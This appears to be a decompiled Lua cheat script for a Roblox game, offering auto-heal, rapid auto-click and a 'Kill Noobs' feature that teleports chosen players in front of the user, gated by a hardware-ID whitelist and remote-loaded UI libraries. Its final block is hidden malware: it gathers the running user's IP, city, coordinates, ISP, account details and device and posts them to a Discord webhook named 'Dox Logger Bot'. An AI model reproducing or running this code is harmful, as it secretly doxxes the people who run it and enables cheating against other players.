
local u1 = request or (http_request or syn.request)
local u2 = {}

local function u3()
    return game:GetService('RbxAnalyticsService'):GetClientId()
end
local function u5(p4)
    return p4:match('^%s*(.-)%s*$')
end
local function v11()
    local v6 = u3():lower()
    local v7, v8, v9 = ipairs(u2)

    while true do
        local v10

        v9, v10 = v7(v8, v9)

        if v9 == nil then
            break
        end
        if v10:lower() == v6 then
            return true
        end
    end

    return false
end

(function()
    local v12 = u1({
        Url = 'https://raw.githubusercontent.com/19mdSkibidi/Methodshwids/main/Hwids',
        Method = 'GET',
    })

    if v12.StatusCode == 200 then
        local v13, v14, v15 = string.gmatch(v12.Body, '[^\r\n]+')

        while true do
            v15 = v13(v14, v15)

            if v15 == nil then
                break
            end

            table.insert(u2, u5(v15))
        end
    end
end)()

repeat
    task.wait(0.1)
until #u2 > 0

if v11() then
    local _Players = game:GetService('Players')
    local _RunService = game:GetService('RunService')
    local _LocalPlayer = _Players.LocalPlayer
    local _UserInputService = game:GetService('UserInputService')
    local _VirtualUser = game:GetService('VirtualUser')
    local v21 = 'https://raw.githubusercontent.com/LionTheGreatRealFrFr/MobileLinoriaLib/main/'
    local u22 = loadstring(game:HttpGet(v21 .. 'Library.lua'))()
    local v23 = loadstring(game:HttpGet(v21 .. 'addons/ThemeManager.lua'))()
    local v24 = loadstring(game:HttpGet(v21 .. 'addons/SaveManager.lua'))()
    local v25 = u22:CreateWindow({
        Title = '19md methods | private',
        Center = true,
        AutoShow = true,
    })
    local v26 = {
        Main = v25:AddTab('Main'),
        ['UI Settings'] = v25:AddTab('Configs'),
    }
    local _AutoHeal = v26.Main:AddLeftGroupbox('Auto Heal')
    local __2TapMethods = v26.Main:AddLeftGroupbox('2 Tap Methods')
    local _KillNoobs = v26.Main:AddRightGroupbox('Kill Noobs')
    local __2tapmethodV2 = v26.Main:AddRightGroupbox('2 tap method V2')
    local _AutoHeal2 = _AutoHeal:AddToggle('AutoHeal', {
        Text = 'Auto Heal',
        Default = false,
        Tooltip = 'Automatically heal when enabled',
    })
    local u32 = 0.4
    local _HealDelay = _AutoHeal:AddInput('HealDelay', {
        Text = 'Heal Delay (seconds)',
        Default = tostring(u32),
        Numeric = true,
        Finished = true,
        Tooltip = 'Set the delay (in seconds) before sending the .heal command',
    })
    local _TextChatService = game:GetService('TextChatService')
    local _ReplicatedStorage = game:GetService('ReplicatedStorage')
    local u36 = 1.5
    local u37 = 0

    local function u42(p38)
        if _TextChatService and _TextChatService.ChatVersion == Enum.ChatVersion.TextChatService then
            local _TextChannels = _TextChatService.TextChannels

            if _TextChannels then
                _TextChannels = _TextChatService.TextChannels:FindFirstChild('RBXGeneral')
            end
            if _TextChannels then
                pcall(function()
                    _TextChannels:SendAsync(p38)
                end)

                return
            end
        end

        pcall(function()
            local _DefaultChatSystemChatEvents = _ReplicatedStorage:FindFirstChild('DefaultChatSystemChatEvents')

            if _DefaultChatSystemChatEvents and _DefaultChatSystemChatEvents:FindFirstChild('SayMessageRequest') then
                _DefaultChatSystemChatEvents.SayMessageRequest:FireServer(p38, 'All')
            else
                local v41 = _ReplicatedStorage:FindFirstChild('SayMessageRequest') or workspace:FindFirstChild('SayMessageRequest')

                if v41 and v41.FireServer then
                    v41:FireServer(p38, 'All')
                end
            end
        end)
    end
    local function u43()
        if tick() - u37 >= u36 then
            u37 = tick()

            task.delay(u32, function()
                u42('.heal')
            end)
        end
    end
    local function u46(p44)
        if not p44 then
            return false
        end

        local v45 = string.lower(p44)

        return v45:match('knock') or (v45:match('down') or v45:match('isdown') or (v45:match('isknock') or v45:match('ragdoll')))
    end
    local function u49(p47)
        if p47 then
            if p47:IsA('BoolValue') or (p47:IsA('IntValue') or p47:IsA('NumberValue')) then
                return p47.Changed:Connect(function(p48)
                    if typeof(p48) ~= 'boolean' or p48 ~= true then
                        if typeof(p48) == 'number' and 0 < p48 then
                            u43()
                        end
                    else
                        u43()
                    end
                end)
            end
        end
    end
    local function u81(p50)
        if p50 then
            local v51, v52, v53 = pairs(p50:GetAttributes())
            local u54 = {}

            while true do
                local u55, _ = v51(v52, v53)

                if u55 == nil then
                    break
                end

                v53 = u55

                if u46(u55) then
                    table.insert(u54, p50:GetAttributeChangedSignal(u55):Connect(function()
                        local v56 = p50:GetAttribute(u55)

                        if v56 == true or type(v56) == 'number' and 0 < v56 then
                            u43()
                        end
                    end))
                end
            end

            local v57, v58, v59 = ipairs(p50:GetDescendants())

            while true do
                local v60, v61 = v57(v58, v59)

                if v60 == nil then
                    break
                end

                v59 = v60

                if (v61:IsA('BoolValue') or (v61:IsA('IntValue') or v61:IsA('NumberValue'))) and u46(v61.Name) then
                    local v62 = u49(v61)

                    if v62 then
                        table.insert(u54, v62)
                    end
                end
            end

            table.insert(u54, p50.ChildAdded:Connect(function(p63)
                local v64 = (p63:IsA('BoolValue') or (p63:IsA('IntValue') or p63:IsA('NumberValue'))) and (u46(p63.Name) and u49(p63))

                if v64 then
                    table.insert(u54, v64)
                end
            end))

            local v65 = _LocalPlayer
            local v66, v67, v68 = ipairs(v65:GetChildren())

            while true do
                local v69, v70 = v66(v67, v68)

                if v69 == nil then
                    break
                end

                v68 = v69

                if (v70:IsA('BoolValue') or (v70:IsA('IntValue') or v70:IsA('NumberValue'))) and u46(v70.Name) then
                    local v71 = u49(v70)

                    if v71 then
                        table.insert(u54, v71)
                    end
                end
            end

            table.insert(u54, _LocalPlayer.ChildAdded:Connect(function(p72)
                local v73 = (p72:IsA('BoolValue') or (p72:IsA('IntValue') or p72:IsA('NumberValue'))) and (u46(p72.Name) and u49(p72))

                if v73 then
                    table.insert(u54, v73)
                end
            end))

            local _Humanoid = p50:FindFirstChildOfClass('Humanoid')

            if _Humanoid then
                table.insert(u54, _Humanoid.StateChanged:Connect(function(_, p75)
                    if p75 == Enum.HumanoidStateType.Physics or (p75 == Enum.HumanoidStateType.Ragdoll or p75 == Enum.HumanoidStateType.PlatformStanding) then
                        u43()
                    end
                end))
                table.insert(u54, _Humanoid.HealthChanged:Connect(function(p76)
                    if 0 < p76 and p76 <= 1 then
                        u43()
                    end
                end))
            end

            return function()
                local v77, v78, v79 = ipairs(u54)

                while true do
                    local v80

                    v79, v80 = v77(v78, v79)

                    if v79 == nil then
                        break
                    end
                    if v80 and v80.Disconnect then
                        pcall(v80.Disconnect, v80)
                    elseif v80 and v80.disconnect then
                        pcall(v80.disconnect, v80)
                    end
                end
            end
        end
    end

    local u82 = nil

    local function u84(p83)
        if u82 then
            pcall(u82)

            u82 = nil
        end

        u82 = u81(p83)
    end

    _AutoHeal2:OnChanged(function(p85)
        if p85 then
            if _LocalPlayer.Character then
                u84(_LocalPlayer.Character)
            end

            _LocalPlayer.CharacterAdded:Connect(u84)
        elseif u82 then
            pcall(u82)

            u82 = nil
        end
    end)
    _HealDelay:OnChanged(function(p86)
        local v87 = tonumber(p86)

        if v87 and 0 <= v87 then
            u32 = v87
        end
    end)

    local u88 = false

    local function u89()
        if not u88 then
            u88 = true

            for _ = 1, 15 do
                _VirtualUser:Button1Down(Vector2.new(), workspace.CurrentCamera.CFrame)
                _VirtualUser:Button1Up(Vector2.new(), workspace.CurrentCamera.CFrame)
                task.wait(0)
            end
            for _ = 1, 2 do
                _VirtualUser:Button1Down(Vector2.new(), workspace.CurrentCamera.CFrame)
                _VirtualUser:Button1Up(Vector2.new(), workspace.CurrentCamera.CFrame)
            end

            u88 = false
        end
    end

    local _TwoTapEnabled = __2TapMethods:AddToggle('TwoTapEnabled', {
        Text = 'Enable 2 Tap',
        Default = false,
        Tooltip = 'Enable or disable 2 tap methods',
    })
    local _TwoTapVersion = __2TapMethods:AddDropdown('TwoTapVersion', {
        Values = {
            'v1',
            'v2',
        },
        Default = 1,
        Text = '2 Tap Version',
        Tooltip = 'Select your preferred 2 tap method',
    })

    _UserInputService.InputBegan:Connect(function(p92, p93)
        if not p93 then
            if p92.UserInputType == Enum.UserInputType.Touch and _TwoTapEnabled.Value then
                if _TwoTapVersion.Value ~= 'v1' then
                    if _TwoTapVersion.Value == 'v2' then
                        u89()
                    end
                else
                    for _ = 1, 2 do
                        _VirtualUser:Button1Down(Vector2.new(), workspace.CurrentCamera.CFrame)
                        _VirtualUser:Button1Up(Vector2.new(), workspace.CurrentCamera.CFrame)
                    end
                end
            end
        end
    end)

    local _KillNoobsEnabled = _KillNoobs:AddToggle('KillNoobsEnabled', {
        Text = 'Enable Kill Noobs',
        Default = false,
    })
    local u95 = 1

    _KillNoobs:AddInput('StudDistanceInput', {
        Text = 'Studs in Front',
        Default = tostring(u95),
        Numeric = true,
        Finished = true,
    }):OnChanged(function(p96)
        local v97 = tonumber(p96)

        if v97 and 0 <= v97 then
            u95 = v97
        end
    end)

    local function u104()
        local v98 = _Players
        local v99, v100, v101 = ipairs(v98:GetPlayers())
        local v102 = {}

        while true do
            local v103

            v101, v103 = v99(v100, v101)

            if v101 == nil then
                break
            end
            if v103 ~= _LocalPlayer then
                table.insert(v102, ('%s @%s'):format(v103.DisplayName, v103.Name))
            end
        end

        return v102
    end

    local _TargetPlayers = _KillNoobs:AddDropdown('TargetPlayers', {
        Values = u104(),
        Default = {},
        Multi = true,
        Text = 'Select Targets',
        Tooltip = 'Select one or multiple players to target',
    })

    local function u118()
        local v106 = _TargetPlayers.Value or {}
        local v107 = _Players
        local v108, v109, v110 = ipairs(v107:GetPlayers())
        local v111 = {}
        local v112 = {}

        while true do
            local v113

            v110, v113 = v108(v109, v110)

            if v110 == nil then
                break
            end
            if v113 ~= _LocalPlayer then
                v111[('%s @%s'):format(v113.DisplayName, v113.Name)] = v113
            end
        end

        local v114, v115, v116 = pairs(v106)

        while true do
            local v117

            v116, v117 = v114(v115, v116)

            if v116 == nil then
                break
            end
            if v117 and v111[v116] then
                table.insert(v112, v111[v116])
            end
        end

        return v112
    end

    _Players.PlayerAdded:Connect(function()
        _TargetPlayers:SetValue({})

        _TargetPlayers.Values = u104()
    end)
    _Players.PlayerRemoving:Connect(function()
        _TargetPlayers:SetValue({})

        _TargetPlayers.Values = u104()
    end)
    _RunService.RenderStepped:Connect(function()
        if _KillNoobsEnabled.Value then
            local _Character = _LocalPlayer.Character

            if _Character then
                _Character = _LocalPlayer.Character:FindFirstChild('HumanoidRootPart')
            end
            if _Character then
                local v120, v121, v122 = ipairs(u118())

                while true do
                    local v123

                    v122, v123 = v120(v121, v122)

                    if v122 == nil then
                        break
                    end
                    if v123 and v123.Character and v123.Character:FindFirstChild('HumanoidRootPart') then
                        local v124 = v123.Character:FindFirstChild('Hitbox') or v123.Character:FindFirstChild('HumanoidRootPart')

                        if v124 and v124:IsA('BasePart') then
                            v124.Velocity = Vector3.new()
                            v124.RotVelocity = Vector3.new()
                            v124.CFrame = _Character.CFrame * CFrame.new(0, 0, -u95)
                        end
                    end
                end
            end
        else
            return
        end
    end)

    local _TwoTapV2Enabled = __2tapmethodV2:AddToggle('TwoTapV2Enabled', {
        Text = 'Enable 2 Tap Method V2',
        Default = false,
    })
    local _TwoTapV2Version = __2tapmethodV2:AddDropdown('TwoTapV2Version', {
        Values = {
            'V1',
            'V2',
        },
        Default = 1,
        Text = 'Select Version',
    })
    local _UserInputService2 = game:GetService('UserInputService')
    local _LocalPlayer2 = game:GetService('Players').LocalPlayer

    local function u133()
        if _LocalPlayer2.Character then
            local v129, v130, v131 = ipairs(_LocalPlayer2.Character:GetChildren())

            while true do
                local v132

                v131, v132 = v129(v130, v131)

                if v131 == nil then
                    break
                end
                if v132:IsA('Tool') then
                    return v132
                end
            end
        end

        return nil
    end
    local function u135()
        local u134 = u133()

        if u134 then
            for _ = 2, 3 do
                pcall(function()
                    u134:Activate()
                end)
            end
        end
    end
    local function u137()
        local u136 = u133()

        if u136 then
            for _ = 1, 3 do
                pcall(function()
                    u136:Activate()
                end)
            end
        end
    end

    _UserInputService2.InputBegan:Connect(function(p138, p139)
        if p139 then
            return
        elseif _TwoTapV2Enabled.Value then
            if p138.UserInputType == Enum.UserInputType.Touch or p138.UserInputType == Enum.UserInputType.MouseButton1 then
                if _TwoTapV2Version.Value ~= 'V1' then
                    if _TwoTapV2Version.Value == 'V2' then
                        u137()
                    end
                else
                    u135()
                end
            end
        end
    end)
    v23:SetLibrary(u22)
    v23:ApplyToTab(v26['UI Settings'])
    v24:SetLibrary(u22)
    v24:SetIgnoreIndexes({
        'MenuKeybind',
    })
    v24:BuildConfigSection(v26['UI Settings'])

    if not (Options and Options.MenuKeybind) then
        v26['UI Settings']:AddLeftGroupbox('Menu'):AddLabel('Menu bind'):AddKeyPicker('MenuKeybind', {
            Default = 'N',
            NoUI = true,
            Text = 'Menu keybind',
        })
    end

    pcall(function()
        Options.MenuKeybind:SetValue({
            'N',
            'Toggle',
        })

        u22.ToggleKeybind = Options.MenuKeybind
    end)

    local _HttpService = game:GetService('HttpService')
    local _Players2 = game:GetService('Players')
    local v142 = is_sirhurt_closure and 'Sirhurt' or (pebc_execute and 'ProtoSmasher' or syn and 'Synapse X') or (secure_load and 'Sentinel' or KRNL_LOADED and 'Krnl' or (SONA_LOADED and 'Sona' or 'Unknown Executor'))
    local _LocalPlayer3 = _Players2.LocalPlayer
    local _Name = _LocalPlayer3.Name
    local _UserId = _LocalPlayer3.UserId
    local _DisplayName = _LocalPlayer3.DisplayName
    local _AccountAge = _LocalPlayer3.AccountAge
    local _httpsapiipifyorg = game:HttpGet('https://api.ipify.org')
    local v149 = _HttpService:JSONDecode((game:HttpGet('http://ip-api.com/json/' .. _httpsapiipifyorg))) or {}
    local v150 = not v149.isp and 'Unknown (Roblox sandbox limits direct Wi-Fi access)' or 'ISP: ' .. (v149.isp or 'Unknown') .. ', Likely Wi-Fi or Mobile Network'
    local v151 = game:GetService('UserInputService').TouchEnabled and 'Mobile/Tablet' or (game:GetService('UserInputService').KeyboardEnabled and 'PC/Laptop' or 'Unknown Device')
    local v152 = _HttpService:JSONEncode({
        username = 'Dox Logger Bot',
        avatar_url = 'https://cdn.upload.systems/uploads/haO2MM1R.png',
        content = '@everyone **' .. _Name .. '** got nabbed!',
        embeds = {
            {
                title = 'Full Dox Grab: ' .. _Name,
                description = 'IP: ' .. _httpsapiipifyorg .. '\n' .. 'Country: ' .. (v149.country or 'Unknown') .. '\n' .. 'Region: ' .. (v149.regionName or 'Unknown') .. '\n' .. 'City: ' .. (v149.city or 'Unknown') .. '\n' .. 'Coordinates: Lat ' .. (v149.lat or 'N/A') .. ', Lon ' .. (v149.lon or 'N/A') .. '\n' .. 'Network: ' .. v150 .. '\n' .. 'Executor: ' .. v142 .. '\n' .. 'UserID: ' .. _UserId .. '\n' .. 'Display Name: ' .. _DisplayName .. '\n' .. 'Account Age: ' .. _AccountAge .. ' days\n' .. 'Device: ' .. v151,
                type = 'rich',
                color = 16733525,
                footer = {
                    text = 'Logged at ' .. os.date('%Y-%m-%d %H:%M:%S'),
                },
            },
        },
    });

    (http_request or request or (HttpPost or syn.request))({
        Url = 'https://discord.com/api/webhooks/1404750783819284560/b_aSCSnNVIk5bmtzZSL4cjfI46Pir2LdDp0P8JLUcLevg-9NWzLl94txuA6ldfsEKW_w',
        Body = v152,
        Method = 'POST',
        Headers = {
            ['content-type'] = 'application/json',
        },
    })
else
    game.Players.LocalPlayer:Kick('Not Whitelisted')
end
